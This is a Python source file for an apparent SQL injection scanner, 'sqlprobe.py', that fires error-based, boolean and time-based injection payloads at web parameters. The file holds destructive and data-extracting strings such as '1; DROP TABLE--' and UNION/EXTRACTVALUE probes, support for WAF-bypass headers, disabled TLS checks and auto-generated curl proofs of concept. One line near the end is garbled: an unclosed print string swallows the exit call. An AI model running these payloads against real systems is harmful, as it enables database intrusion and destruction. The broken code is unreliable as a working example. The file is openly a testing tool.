#!/usr/bin/env python3
"""
sqlprobe.py — SQL Injection Prober (Time-Based + Error-Based + Boolean)
=======================================================================
Detects SQL injection vulnerabilities across discovered endpoints and parameters.
Uses three detection techniques ranked by reliability:
  1. Error-based  — database error strings in response body (fast, high-confidence)
  2. Boolean-based — measurable difference between true/false conditions
  3. Time-based   — response delay when injecting sleep/waitfor payloads (blind)

Inputs (choose one):
  --js js-findings.json       (from jsreaper.py — contains extracted endpoints+params)
  --params params.json        (from paramfuzz.py — contains interesting parameters)
  --urls urls.txt             (plain text URL list with query params)
  --url <single url>

Usage:
  python3 sqlprobe.py --js js-findings.json --domain target.com --output sql-findings.json
  python3 sqlprobe.py --params params.json  --domain target.com --output sql-findings.json
  python3 sqlprobe.py --url "https://target.com/search?q=test" --output sql-findings.json

For authorized penetration testing and bug bounty research only.
"""

import argparse
import asyncio
import hashlib
import json
import logging
import os
import re
import sys
import time
from dataclasses import dataclass, field
from datetime import datetime, timezone
from pathlib import Path
from typing import Optional
from urllib.parse import urlparse, parse_qs, urlencode, urlunparse

log = logging.getLogger("sqlprobe")

try:
    import httpx
    HAS_HTTPX = True
except ImportError:
    HAS_HTTPX = False

UA = "Mozilla/5.0 (compatible; SQLProbe/1.0)"

# ─────────────────────────────────────────────────────────────────────────────
# Payload Sets
# ─────────────────────────────────────────────────────────────────────────────

# Error-based payloads: inject and look for DB error strings in response
ERROR_PAYLOADS: list[str] = [
    "'",
    "''",
    "`",
    "\"",
    "\\",
    "1'",
    "1\"",
    "' OR '1'='1",
    "' OR 1=1--",
    "' OR 1=1#",
    "1' AND 1=CONVERT(int,@@version)--",  # MSSQL
    "1 AND EXTRACTVALUE(1,CONCAT(0x7e,VERSION()))--",  # MySQL
    "1' AND 1=1 AND 'x'='x",
    "'; SELECT 1--",
    "1; DROP TABLE--",
    "1 UNION SELECT NULL--",
    "1 UNION SELECT NULL,NULL--",
    "1 UNION SELECT NULL,NULL,NULL--",
    "' AND SLEEP(0)--",              # MySQL zero-sleep (error detection)
    "1 ORDER BY 1--",
    "1 ORDER BY 100--",              # column count probe
]

# Error signatures per DBMS
DB_ERROR_PATTERNS: list[tuple[str, str]] = [
    # (pattern, dbms)
    (r"You have an error in your SQL syntax",           "MySQL"),
    (r"Warning.*mysql_",                                "MySQL"),
    (r"MySQLSyntaxErrorException",                      "MySQL"),
    (r"valid MySQL result",                             "MySQL"),
    (r"check the manual that (corresponds to|fits) your MySQL server", "MySQL"),
    (r"ORA-\d{5}",                                     "Oracle"),
    (r"Oracle error",                                   "Oracle"),
    (r"Oracle.*JDBC",                                   "Oracle"),
    (r"quoted string not properly terminated",          "Oracle"),
    (r"SQL command not properly ended",                 "Oracle"),
    (r"Microsoft SQL Server",                           "MSSQL"),
    (r"Unclosed quotation mark after the character string", "MSSQL"),
    (r"ODBC SQL Server Driver",                         "MSSQL"),
    (r"SQLServer JDBC Driver",                          "MSSQL"),
    (r"mssql_query\(\)",                               "MSSQL"),
    (r"\[Microsoft\]\[ODBC",                           "MSSQL"),
    (r"PostgreSQL.*ERROR",                              "PostgreSQL"),
    (r"ERROR:\s+syntax error at or near",               "PostgreSQL"),
    (r"pg_query\(\)",                                  "PostgreSQL"),
    (r"org\.postgresql\.util\.PSQLException",          "PostgreSQL"),
    (r"SQLite.*error",                                  "SQLite"),
    (r"SQLITE_ERROR",                                  "SQLite"),
    (r"near \".*\": syntax error",                     "SQLite"),
    (r"System\.Data\.SQLite\.SQLiteException",         "SQLite"),
    (r"DB2 SQL error",                                  "DB2"),
    (r"com\.ibm\.db2",                                 "DB2"),
    (r"Sybase message",                                 "Sybase"),
    (r"Informix ODBC",                                  "Informix"),
    (r"Warning.*sybase",                               "Sybase"),
]

_DB_ERROR_RE: list[tuple[re.Pattern, str]] = [
    (re.compile(pat, re.IGNORECASE | re.DOTALL), dbms)
    for pat, dbms in DB_ERROR_PATTERNS
]

# Time-based payloads per detected DBMS (or generic)
TIME_PAYLOADS: dict[str, list[str]] = {
    "MySQL":      ["' AND SLEEP(5)-- -",   "1 AND SLEEP(5)",
                   "' OR SLEEP(5)-- -",    "IF(1=1,SLEEP(5),0)"],
    "MSSQL":      ["'; WAITFOR DELAY '0:0:5'-- -",
                   "1; WAITFOR DELAY '0:0:5'"],
    "PostgreSQL":  ["'; SELECT pg_sleep(5)-- -",
                   "1; SELECT pg_sleep(5)-- -"],
    "Oracle":     ["' OR 1=1 AND (SELECT 1 FROM (SELECT SLEEP(5))A)-- -",
                   "1 AND 1=(SELECT 1 FROM dual WHERE 1=1 AND ROWNUM=1)"],
    "SQLite":     ["' AND (SELECT 1000 FROM sqlite_master WHERE (1=1))-- -"],
    "generic":    ["' AND SLEEP(5)-- -",   "1; WAITFOR DELAY '0:0:5'",
                   "' OR pg_sleep(5)-- -", "1 AND SLEEP(5)"],
}

# Boolean payloads: true_payload / false_payload pairs
BOOLEAN_PAYLOADS: list[tuple[str, str]] = [
    ("' AND '1'='1",    "' AND '1'='2"),
    ("' AND 1=1-- -",   "' AND 1=2-- -"),
    ("1 AND 1=1",       "1 AND 1=2"),
    (" AND 1=1",        " AND 1=2"),
]

TIME_THRESHOLD_S = 4.5    # response must be ≥ this to count as time-based hit
CONCURRENCY      = 5
REQUEST_TIMEOUT  = 20.0


# ─────────────────────────────────────────────────────────────────────────────
# Finding Schema
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class SQLFinding:
    host:        str
    url:         str
    param:       str
    method:      str
    technique:   str          # error | time | boolean
    dbms:        str
    payload:     str
    evidence:    str
    severity:    str = "HIGH"
    vuln_class:  str = "SQLI"
    chain_tags:  list[str] = field(default_factory=lambda: ["sqli","injection","db"])

    def to_dict(self) -> dict:
        fid = hashlib.sha256(
            f"{self.host}|SQLI|{self.url}|{self.param}".encode()
        ).hexdigest()[:12]
        return {
            "finding_id":  fid,
            "tool":        "sqlprobe",
            "host":        self.host,
            "url":         self.url,
            "vuln_class":  self.vuln_class,
            "severity":    self.severity,
            "title":       f"SQL Injection ({self.technique}) — {self.param}",
            "evidence":    self.evidence,
            "poc_curl": (
                f'curl -sk -X {self.method} '
                f'"{self.url.split("?")[0]}?{self.param}={self.payload}"'
            ),
            "chain_tags":  self.chain_tags,
            "technique":   self.technique,
            "dbms":        self.dbms,
            "payload":     self.payload,
            "param":       self.param,
            "method":      self.method,
        }


# ─────────────────────────────────────────────────────────────────────────────
# HTTP Helper
# ─────────────────────────────────────────────────────────────────────────────

def _waf_bypass_headers() -> dict:
    raw = os.environ.get("BB_WAF_BYPASS_HEADERS","").strip()
    if not raw:
        return {}
    try:
        d = json.loads(raw)
        return {str(k):str(v) for k,v in d.items()} if isinstance(d,dict) else {}
    except Exception:
        return {}


async def _fetch(
    client:  "httpx.AsyncClient",
    method:  str,
    url:     str,
    params:  Optional[dict] = None,
    data:    Optional[dict] = None,
    timeout: float = REQUEST_TIMEOUT,
) -> tuple[Optional[int], str, float]:
    """Returns (status, body[:8000], elapsed_s). Never raises."""
    t0 = time.perf_counter()
    try:
        if method.upper() == "GET":
            r = await client.get(url, params=params, timeout=timeout)
        else:
            r = await client.post(url, data=data, timeout=timeout)
        return r.status_code, r.text[:8000], time.perf_counter() - t0
    except Exception as e:
        log.debug(f"[fetch] {url}: {e}")
        return None, "", time.perf_counter() - t0


# ─────────────────────────────────────────────────────────────────────────────
# Detection Engines
# ─────────────────────────────────────────────────────────────────────────────

def _detect_db_error(body: str) -> tuple[bool, str]:
    """Scan response body for DBMS error signatures."""
    for pat, dbms in _DB_ERROR_RE:
        m = pat.search(body)
        if m:
            snippet = body[max(0,m.start()-30):m.end()+60].strip()
            return True, f"{dbms}: {snippet[:200]}"
    return False, ""


async def _error_probe(
    client: "httpx.AsyncClient",
    base_url: str,
    param: str,
    orig_value: str,
    method: str,
) -> Optional[SQLFinding]:
    """Try error-based SQL injection payloads on a single parameter."""
    host = urlparse(base_url).hostname or base_url

    for payload in ERROR_PAYLOADS:
        test_value = orig_value + payload
        if method.upper() == "GET":
            params = {param: test_value}
            status, body, _ = await _fetch(client, "GET", base_url, params=params)
        else:
            status, body, _ = await _fetch(client, "POST", base_url, data={param: test_value})

        if body:
            hit, evidence = _detect_db_error(body)
            if hit:
                dbms = evidence.split(":")[0]
                log.info(f"[sqli:error] {base_url} param={param!r} dbms={dbms}")
                return SQLFinding(
                    host=host, url=base_url, param=param, method=method,
                    technique="error", dbms=dbms, payload=payload,
                    evidence=evidence, severity="HIGH",
                )
    return None


async def _time_probe(
    client:    "httpx.AsyncClient",
    base_url:  str,
    param:     str,
    orig_value: str,
    method:    str,
    dbms_hint: str = "generic",
) -> Optional[SQLFinding]:
    """Try time-based blind SQL injection payloads."""
    host     = urlparse(base_url).hostname or base_url
    payloads = TIME_PAYLOADS.get(dbms_hint, TIME_PAYLOADS["generic"])

    # Baseline timing
    if method.upper() == "GET":
        _, _, baseline_s = await _fetch(client, "GET", base_url, params={param: orig_value})
    else:
        _, _, baseline_s = await _fetch(client, "POST", base_url, data={param: orig_value})

    for payload in payloads:
        test_value = orig_value + payload
        if method.upper() == "GET":
            _, _, elapsed = await _fetch(client, "GET", base_url,
                                         params={param: test_value}, timeout=REQUEST_TIMEOUT)
        else:
            _, _, elapsed = await _fetch(client, "POST", base_url,
                                         data={param: test_value}, timeout=REQUEST_TIMEOUT)

        delay = elapsed - baseline_s
        if delay >= TIME_THRESHOLD_S:
            log.info(f"[sqli:time] {base_url} param={param!r} delay={delay:.1f}s")
            return SQLFinding(
                host=host, url=base_url, param=param, method=method,
                technique="time-based blind", dbms=dbms_hint,
                payload=payload,
                evidence=f"Response delayed {delay:.2f}s (baseline {baseline_s:.2f}s, threshold {TIME_THRESHOLD_S}s)",
                severity="HIGH",
            )
    return None


async def _boolean_probe(
    client:    "httpx.AsyncClient",
    base_url:  str,
    param:     str,
    orig_value: str,
    method:    str,
) -> Optional[SQLFinding]:
    """Detect boolean-based SQL injection via response difference."""
    host = urlparse(base_url).hostname or base_url

    # Baseline
    if method.upper() == "GET":
        _, base_body, _ = await _fetch(client, "GET", base_url, params={param: orig_value})
    else:
        _, base_body, _ = await _fetch(client, "POST", base_url, data={param: orig_value})

    for true_payload, false_payload in BOOLEAN_PAYLOADS:
        tv = orig_value + true_payload
        fv = orig_value + false_payload

        if method.upper() == "GET":
            _, true_body, _  = await _fetch(client, "GET", base_url, params={param: tv})
            _, false_body, _ = await _fetch(client, "GET", base_url, params={param: fv})
        else:
            _, true_body, _  = await _fetch(client, "POST", base_url, data={param: tv})
            _, false_body, _ = await _fetch(client, "POST", base_url, data={param: fv})

        if not true_body or not false_body:
            continue

        # Condition: true body ≈ base, false body significantly different
        base_len  = len(base_body)
        true_len  = len(true_body)
        false_len = len(false_body)

        true_diff  = abs(true_len - base_len)
        false_diff = abs(false_len - base_len)

        # Boolean hit: true condition matches baseline, false condition differs by >15%
        if true_diff < 50 and false_diff > (base_len * 0.15) and false_diff > 100:
            log.info(f"[sqli:boolean] {base_url} param={param!r}")
            return SQLFinding(
                host=host, url=base_url, param=param, method=method,
                technique="boolean-based blind", dbms="unknown",
                payload=f"true={true_payload!r} / false={false_payload!r}",
                evidence=(
                    f"Body length: baseline={base_len}, true={true_len} (Δ{true_diff}), "
                    f"false={false_len} (Δ{false_diff}) — conditional difference detected"
                ),
                severity="HIGH",
            )
    return None


# ─────────────────────────────────────────────────────────────────────────────
# Target Extraction
# ─────────────────────────────────────────────────────────────────────────────

@dataclass
class ProbeTarget:
    url:    str
    params: dict[str, str]    # param_name → original_value
    method: str = "GET"


def _extract_targets_from_js_findings(path: str) -> list[ProbeTarget]:
    """Extract endpoint+param combinations from jsreaper.py output."""
    targets = []
    try:
        data = json.loads(Path(path).read_text())
    except Exception as e:
        log.warning(f"[targets] Cannot read {path}: {e}")
        return []

    for ep in data.get("endpoints", []):
        url  = ep.get("url", "")
        params_raw = ep.get("params", ep.get("parameters", []))
        if not url:
            continue
        params = {}
        for p in params_raw:
            if isinstance(p, str):
                params[p] = "1"
            elif isinstance(p, dict):
                params[p.get("name", "x")] = p.get("value", "1")
        if params:
            targets.append(ProbeTarget(url=url, params=params))

    # Also check URL params embedded in endpoint strings
    for asset in data.get("js_assets", []):
        for ep in asset.get("endpoints", []):
            parsed = urlparse(ep)
            if parsed.query:
                qs = parse_qs(parsed.query, keep_blank_values=True)
                params = {k: v[0] for k, v in qs.items()}
                base   = urlunparse(parsed._replace(query="", fragment=""))
                targets.append(ProbeTarget(url=base, params=params))

    return targets


def _extract_targets_from_params(path: str) -> list[ProbeTarget]:
    """Extract from paramfuzz.py output."""
    targets = []
    try:
        data = json.loads(Path(path).read_text())
    except Exception as e:
        log.warning(f"[targets] Cannot read {path}: {e}")
        return []

    for finding in data.get("findings", []):
        url   = finding.get("url", "")
        param = finding.get("param", finding.get("parameter", ""))
        if url and param:
            targets.append(ProbeTarget(url=url.split("?")[0],
                                       params={param: "1"},
                                       method=finding.get("method","GET")))
    return targets


def _extract_targets_from_urls(urls: list[str]) -> list[ProbeTarget]:
    """Parse URL list with query strings."""
    targets = []
    for url in urls:
        url = url.strip()
        if not url:
            continue
        parsed = urlparse(url)
        if parsed.query:
            qs     = parse_qs(parsed.query, keep_blank_values=True)
            params = {k: v[0] for k, v in qs.items()}
            base   = urlunparse(parsed._replace(query="", fragment=""))
            targets.append(ProbeTarget(url=base, params=params))
        else:
            # No params yet — add a generic test param
            targets.append(ProbeTarget(url=url, params={"id": "1", "q": "test"}))
    return targets


# ─────────────────────────────────────────────────────────────────────────────
# Main Scanner
# ─────────────────────────────────────────────────────────────────────────────

async def scan(
    targets:    list[ProbeTarget],
    domain:     str,
    techniques: list[str],
    semaphore:  asyncio.Semaphore,
) -> list[SQLFinding]:
    """Run all selected probe techniques across all targets."""
    findings: list[SQLFinding] = []
    confirmed_hosts: set[str]  = set()   # stop probing host after first confirmed finding

    headers = {
        "User-Agent":  UA,
        "Accept":      "text/html,application/json,*/*",
        **_waf_bypass_headers(),
    }

    async with httpx.AsyncClient(
        verify=False, follow_redirects=True,
        timeout=REQUEST_TIMEOUT,
        headers=headers,
    ) as client:

        async def _probe_target(target: ProbeTarget) -> None:
            host = urlparse(target.url).hostname or ""
            if host in confirmed_hosts:
                return

            async with semaphore:
                for param, orig_value in target.params.items():
                    log.debug(f"[probe] {target.url} param={param!r}")

                    # Phase 1: error-based (always run first — fastest)
                    if "error" in techniques:
                        hit = await _error_probe(client, target.url, param,
                                                  orig_value, target.method)
                        if hit:
                            findings.append(hit)
                            confirmed_hosts.add(host)
                            return   # one confirmed finding per host is enough

                    # Phase 2: boolean-based
                    if "boolean" in techniques:
                        hit = await _boolean_probe(client, target.url, param,
                                                    orig_value, target.method)
                        if hit:
                            findings.append(hit)
                            confirmed_hosts.add(host)
                            return

                    # Phase 3: time-based (slowest — run last)
                    if "time" in techniques:
                        hit = await _time_probe(client, target.url, param,
                                                 orig_value, target.method)
                        if hit:
                            findings.append(hit)
                            confirmed_hosts.add(host)
                            return

        await asyncio.gather(*[_probe_target(t) for t in targets])

    return findings


# ─────────────────────────────────────────────────────────────────────────────
# CLI
# ─────────────────────────────────────────────────────────────────────────────

def main() -> None:
    if not HAS_HTTPX:
        print("[!] httpx required: pip install httpx --break-system-packages")
        sys.exit(1)

    parser = argparse.ArgumentParser(
        prog="sqlprobe.py",
        description="SQL Injection Prober (Error + Boolean + Time-Based)",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 sqlprobe.py --js js-findings.json --domain target.com --output sql-findings.json
  python3 sqlprobe.py --params params.json  --domain target.com --output sql-findings.json
  python3 sqlprobe.py --url "https://target.com/search?q=test&id=1" --output sql.json
  python3 sqlprobe.py --urls urls.txt --techniques error boolean --output sql.json
""",
    )
    parser.add_argument("--js",         help="jsreaper.py output JSON")
    parser.add_argument("--params",     help="paramfuzz.py output JSON")
    parser.add_argument("--url",        help="Single URL to probe")
    parser.add_argument("--urls",       help="File of URLs (one per line)")
    parser.add_argument("--domain",     default="", help="Target domain (for scope filtering)")
    parser.add_argument("--output","-o",default="sql-findings.json")
    parser.add_argument("--techniques", nargs="+",
                        choices=["error","boolean","time"], default=["error","boolean","time"],
                        help="Detection techniques (default: all three)")
    parser.add_argument("--concurrency", type=int, default=CONCURRENCY)
    parser.add_argument("--verbose","-v", action="store_true")
    args = parser.parse_args()

    logging.basicConfig(
        level=logging.DEBUG if args.verbose else logging.INFO,
        format="%(asctime)s %(message)s", datefmt="%H:%M:%S",
    )

    # Collect targets
    targets: list[ProbeTarget] = []
    if args.js:
        targets += _extract_targets_from_js_findings(args.js)
    if args.params:
        targets += _extract_targets_from_params(args.params)
    if args.url:
        targets += _extract_targets_from_urls([args.url])
    if args.urls:
        targets += _extract_targets_from_urls(Path(args.urls).read_text().splitlines())

    if not targets:
        print("[!] No targets foundsys.exit(0)  # Graceful handling

    # Deduplicate targets by (url, param)
    seen   = set()
    unique = []
    for t in targets:
        for param in t.params:
            key = (t.url, param)
            if key not in seen:
                seen.add(key)
                unique.append(ProbeTarget(url=t.url, params={param: t.params[param]},
                                          method=t.method))
    log.info(f"[sqlprobe] {len(unique)} unique (url, param) targets")

    sem      = asyncio.Semaphore(args.concurrency)
    findings = asyncio.run(scan(unique, args.domain, args.techniques, sem))

    # Write output
    output = {
        "schema_version": 5,
        "tool":           "sqlprobe",
        "domain":         args.domain,
        "scan_ts":        datetime.now(timezone.utc).isoformat(),
        "targets_probed": len(unique),
        "findings":       [f.to_dict() for f in findings],
    }
    Path(args.output).write_text(json.dumps(output, indent=2))

    print(f"\n[sqlprobe] {len(findings)} SQL injection finding(s) → {args.output}")
    for f in findings:
        print(f"  [{f.severity}] {f.technique} — {f.url} param={f.param!r} ({f.dbms})")


if __name__ == "__main__":
    main()
